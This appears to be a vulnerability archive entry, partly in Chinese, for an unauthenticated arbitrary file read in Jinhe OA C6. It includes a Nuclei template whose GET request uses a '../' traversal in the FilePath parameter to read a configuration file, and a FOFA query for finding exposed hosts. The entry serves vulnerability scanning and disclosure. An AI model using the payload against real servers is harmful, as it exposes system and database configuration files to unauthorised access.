---
title: 'jinhe-oa-c6-upload-lfi: Jinhe OA_C6_UploadFileDownLoadnew - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: Jinhe OA C6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-upload-lfi.yaml
biupoc_url: https://poc.biu.life/ti/WVT2RZgERtBHSpeqtT5nq7Jsvw-7z0wxMdpdlEqRdS1Boc-xxPwd4slfas44IJkCgMTGd4frCC9BtMESbmgvGCavMB6-N13XaVsRJVB7oeNCU5E1pqE2RC81BctyqA
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/7990
- https://s4e.io/tools/jinhe-oa-c6-upload-lfi
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-uploadfiledownloadnew-fileread.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
---

# jinhe-oa-c6-upload-lfi: Jinhe OA_C6_UploadFileDownLoadnew - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WVT2RZgERtBHSpeqtT5nq7Jsvw-7z0wxMdpdlEqRdS1Boc-xxPwd4slfas44IJkCgMTGd4frCC9BtMESbmgvGCavMB6-N13XaVsRJVB7oeNCU5E1pqE2RC81BctyqA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jinhe OA C6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the UploadFileDownLoadnew.aspx interface of Jinhe OA C6. An unauthenticated attacker can use this vulnerability to read important system files (such as database configuration files, system configuration files), database configuration files, etc., causing the website to be in Extremely unsafe state.

## PoC

```yaml
id: jinhe-oa-c6-upload-lfi

info:
  name: Jinhe OA_C6_UploadFileDownLoadnew - Arbitrary File Read
  author: pussycat0x
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the UploadFileDownLoadnew.aspx interface of Jinhe OA C6. An unauthenticated attacker can use this vulnerability to read important system files (such as database configuration files, system configuration files), database configuration files, etc., causing the website to be in Extremely unsafe state.
  reference:
    - https://github.com/wy876/POC/blob/main/%E9%87%91%E5%92%8COA_C6_UploadFileDownLoadnew%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
    verified: true
    fofa-query: body="JHSoft.Web.AddMenu" || app="金和网络-金和OA"
  tags: jinhe-oa-c6,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/c6/JHSoft.Web.CustomQuery/UploadFileDownLoadnew.aspx/?FilePath=../Resource/JHFileConfig.ini"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "MaxFolderTotal=1"
          - "[JHFile]"
          - "FolderTotal=1"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100d357c0688f37741e0398e8b448f1bba257eaacfdd091861e4383449a4f36b095022100946705a813c3c6013172cc56fd2ea4ba7b29996dc8b0fdd537d3f4292c9e557f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jinhe-oa-c6-upload-lfi-jinhe-oa-c6-uploadfiledownloadnew-arbitrary-file-read.yaml`](../../pocs/2025/2025_jinhe-oa-c6-upload-lfi-jinhe-oa-c6-uploadfiledownloadnew-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-upload-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7990
- https://s4e.io/tools/jinhe-oa-c6-upload-lfi
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/jinhe/jinhe-oa-c6-uploadfiledownloadnew-fileread.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
